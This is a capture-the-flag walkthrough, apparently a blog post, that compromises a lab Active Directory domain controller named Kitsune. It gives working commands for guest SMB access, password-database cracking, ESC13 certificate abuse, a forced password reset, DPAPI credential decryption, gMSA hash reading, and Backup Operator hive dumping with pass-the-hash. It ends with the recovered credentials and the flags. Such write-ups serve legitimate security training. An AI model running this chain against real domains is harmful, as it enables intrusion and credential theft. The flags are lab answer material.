+++
title = "Kitsune - Walkthrough"
date = "2026-11-26"
author = "nvru"
description = "Walkthrough for the Kitsune machine (Easy Windows / Active Directory)."
tags = [
  "ctf",
  "walkthrough",
  "windows",
  "active-directory",
  "smb",
  "password-safe",
  "bloodhound",
  "adcs",
  "esc13",
  "gmsa",
  "backup-operator",
  "privilege-escalation",
  "easy"
]
draft = false
+++

## Overview

- **Platform:** HackSmarter
- **OS:** Windows
- **Difficulty:** `Easy`
- **Attacker IP:** `10.1.68.87`
- **Target Machine:** `10.200.124.206`

The objective was to perform an internal penetration test against the client's Domain Controller, identify vulnerabilities, and assess the potential for full Active Directory domain compromise.

---

## Port Scanning

### RustScan

```bash
rustscan -a 10.200.124.206 -b 500 -- -Pn -sC -sV -A -oN nmap/init
```

### Results

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows NetBIOS
389/tcp   open  ldap          Microsoft Active Directory LDAP
445/tcp   open  microsoft-ds  SMB
464/tcp   open  kpasswd5      Kerberos Password Service
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP
636/tcp   open  ssl/ldap      Microsoft Active Directory LDAPS
3268/tcp  open  ldap          Active Directory Global Catalog
3269/tcp  open  ssl/ldap      Active Directory Global Catalog over SSL
3389/tcp  open  ms-wbt-server RDP
5985/tcp  open  http          Microsoft HTTPAPI 2.0
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49672/tcp open  msrpc         Microsoft Windows RPC
49673/tcp open  msrpc         Microsoft Windows RPC
49674/tcp open  ncacn_http    Microsoft Windows RPC over HTTP
49693/tcp open  msrpc         Microsoft Windows RPC
49731/tcp open  msrpc         Microsoft Windows RPC
49735/tcp open  msrpc         Microsoft Windows RPC
49779/tcp open  msrpc         Microsoft Windows RPC
```

Additional findings:

- **Hostname:** `DC01`
- **Domain:** `kitsune.local`
- **OS:** Windows, build `26100`
- **Certificate Authority:** `kitsune-DC01-CA`
- **SMB signing:** Enabled and required
- **Clock skew:** Approximately `-15` seconds
- **RDP:** Port `3389` open
- **WinRM:** Port `5985` open

The scan identified a Windows Active Directory Domain Controller exposing the standard AD services: DNS, Kerberos, LDAP, SMB, RDP, and WinRM.

---

## Enumeration

### SMB

I first checked for null credentials, which failed. Guest access with an empty password worked.

```bash
nxc smb 10.200.124.206 -u '' -p '' --shares
```

```bash
nxc smb 10.200.124.206 -u 'guest' -p '' --shares
```

![Guest SMB shares](/images/hsm/kitsune/01.png)

I connected with Impacket using the guest account.

```bash
smbclient.py 'kitsune.local/guest:@DC01.kitsune.local'
```

Inside the `Files` share I found several PDF files and a `.psafe3` file, which is an encrypted database used by Password Safe.

![Password Safe database](/images/hsm/kitsune/02.png)

---

### Password Safe Database

Running `exiftool` on the `.psafe3` file reported it as an MP3 file, which was strange.

![exiftool result](/images/hsm/kitsune/03.png)

The `file` command correctly identified it as a Password Safe database.

![file result](/images/hsm/kitsune/04.png)

I cracked its password with John the Ripper using rockyou.

```bash
pwsafe2john.py logins.psafe3 > psafe_hash
```

```bash
john psafe_hash --wordlist=/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt
```

The password was:

```text
hellokitty
```

![Password cracked](/images/hsm/kitsune/05.png)

The database contained SQL credentials for `root`, network credentials for `ranch`, and an admin login.

![Recovered credentials](/images/hsm/kitsune/06.png)

Checking the PDF files revealed employee names on a timesheet.

![Timesheet PDF](/images/hsm/kitsune/07.png)

---

### Valid Domain User

I tested the recovered `ranch` credentials against SMB and found read/write access on the `Files` share.

```bash
nxc smb DC01.kitsune.local -u ranch -p 'R@nch2026!' --shares
```

![ranch shares](/images/hsm/kitsune/08.png)

With a valid domain account, I collected BloodHound data.

```bash
bloodhound-ce-python -u 'ranch' -p 'R@nch2026!' -d kitsune.local \
  -dc DC01.kitsune.local -ns 10.1.68.87 -c all --zip
```

![BloodHound collection](/images/hsm/kitsune/10.png)

BloodHound showed that the Administrator account was a member of Domain Admins.

![Administrator in Domain Admins](/images/hsm/kitsune/11.png)

---

### AD CS

I checked certificate templates with Certipy.

```bash
certipy find -u 'ranch' -p 'R@nch2026!' -dc-ip 10.1.68.87 \
  -target DC01.kitsune.local -vulnerable -json -output ranch_vul
```

The `Kitsune-User` template was vulnerable to **ESC13**.

![ESC13 template](/images/hsm/kitsune/13.png)

BloodHound also showed that:

- `schlop` was a member of Remote Management Users
- The Help Desk group had `GenericAll` over `schlop`

![Remote Management Users](/images/hsm/kitsune/14.png)

![GenericAll](/images/hsm/kitsune/15.png)

---

## Privilege Escalation

### ranch → schlop

I requested a certificate using the vulnerable template.

```bash
certipy req -u 'ranch@kitsune.local' -p 'R@nch2026!' \
  -dc-ip '10.1.68.87' -target 'DC01.kitsune.local' \
  -ca 'kitsune-DC01-CA' -template 'Kitsune-User'
```

The first request returned a private SSH key instead of the expected PFX, and there was no SSH service on the box. I increased the key size to `4096` and tried again.

![Unexpected SSH key](/images/hsm/kitsune/16.png)

```bash
certipy req -u 'ranch@kitsune.local' -p 'R@nch2026!' \
  -dc-ip '10.1.68.87' -target 'DC01.kitsune.local' \
  -ca 'kitsune-DC01-CA' -template 'Kitsune-User' -key-size 4096
```

This worked.

![Certificate requested](/images/hsm/kitsune/17.png)

I authenticated with the PFX and retrieved a ccache file.

```bash
certipy auth -pfx 'ranch.pfx' -dc-ip '10.1.68.87'
```

![Certificate authentication](/images/hsm/kitsune/18.png)

Using the ccache, I confirmed full write permissions over `schlop`.

```bash
export KRB5CCNAME=ranch.ccache
bloodyAD -d kitsune.local -u ranch --host DC01.kitsune.local -k get writable --right ALL --detail
```

![Writable objects](/images/hsm/kitsune/19.png)

I changed `schlop`'s password with bloodyAD.

```bash
bloodyAD --host DC01.kitsune.local -d kitsune.local -u 'ranch' -k \
  set password 'schlop' 'Password123!'
```

![Password changed](/images/hsm/kitsune/20.png)

I verified the new credentials.

```bash
nxc smb DC01.kitsune.local -u schlop -p 'Password123!' --shares
```

![Verified credentials](/images/hsm/kitsune/21.png)

Since `schlop` was in Remote Management Users, I connected over WinRM.

```bash
evil-winrm-py -i DC01.kitsune.local -u 'schlop' -p 'Password123!'
```

![WinRM as schlop](/images/hsm/kitsune/22.png)

---

### schlop → pebble

In the home directory I found `networkAuth.cred`, containing credentials for `pebble` protected with DPAPI.

![networkAuth.cred](/images/hsm/kitsune/23.png)

Because the file was created by the current user, PowerShell could decrypt it:

```powershell
$cred = Import-CliXml -Path "networkAuth.cred"
$cred.UserName
$cred.GetNetworkCredential().Password
```

![Decrypted credentials](/images/hsm/kitsune/24.png)

The user flag was on the Desktop.

![User flag](/images/hsm/kitsune/26.png)

I verified the recovered credentials against SMB.

```bash
nxc smb DC01.kitsune.local -u 'pebble' -p 'PebbleIs47!' --shares
```

![pebble credentials verified](/images/hsm/kitsune/25.png)

---

### pebble → svc_gmsa$

BloodHound showed that `pebble` was a member of Domain Users and IT.

![pebble groups](/images/hsm/kitsune/27.png)

The IT group had `ReadGMSAPassword` on `SVC_GMSA$`. That account had `SeBackupPrivilege` on the Domain Controller, which would allow dumping NTDS.dit and extracting all domain password hashes.

![ReadGMSAPassword](/images/hsm/kitsune/28.png)

I read the `svc_gmsa$` NTLM hash with NetExec:

```bash
nxc ldap DC01.kitsune.local -u 'pebble' -p 'PebbleIs47!' --gmsa
```

![GMSA hash](/images/hsm/kitsune/29.png)

The hash was:

```text
b8696283f6628ac0ccee1434a519ba06
```

I authenticated as the GMSA account.

```bash
nxc smb DC01.kitsune.local -u 'svc_gmsa$' \
  -H 'b8696283f6628ac0ccee1434a519ba06' --shares
```

![GMSA SMB authentication](/images/hsm/kitsune/30.png)

---

### Domain Compromise

Because `SVC_GMSA$` was a member of Backup Operators, I could remotely back up the SAM and SYSTEM registry hives from the Domain Controller. Backup Operators do not have the replication rights required for DCSync, so credentials had to be extracted offline instead.

```bash
nxc smb DC01.kitsune.local -u svc_gmsa$ \
  -H 'b8696283f6628ac0ccee1434a519ba06' -M backup_operator
```

![backup_operator](/images/hsm/kitsune/31.png)

This returned the Administrator hash:

```text
2dffec5d0dda0cbc8bf571471641e001
```

I authenticated as Administrator over WinRM.

```bash
evil-winrm-py -i DC01.kitsune.local -u Administrator -H '2dffec5d0dda0cbc8bf571471641e001'
```

![Administrator shell](/images/hsm/kitsune/32.png)

The root flag was in `C:\Users\Administrator\Desktop`.

![Root flag](/images/hsm/kitsune/33.png)

---

## Tools

```bash
pipx install git+https://github.com/Pennyw0rth/NetExec
pipx install impacket
pipx install bloodhound-ce
```

```bash
pipx install certipy-ad
```

```bash
pipx install evil-winrm-py
```

---

## Credentials

```text
guest:(empty)
ranch:R@nch2026!
Password Safe:hellokitty
schlop:Password123!
pebble:PebbleIs47!
svc_gmsa$:b8696283f6628ac0ccee1434a519ba06
Administrator:2dffec5d0dda0cbc8bf571471641e001
```

---

## Flags

```text
user:HSM{823c2a4327e8b2e6bd762996115c071a}
root:HSM{13c4897877292fc104173ad41e4d166a}
```
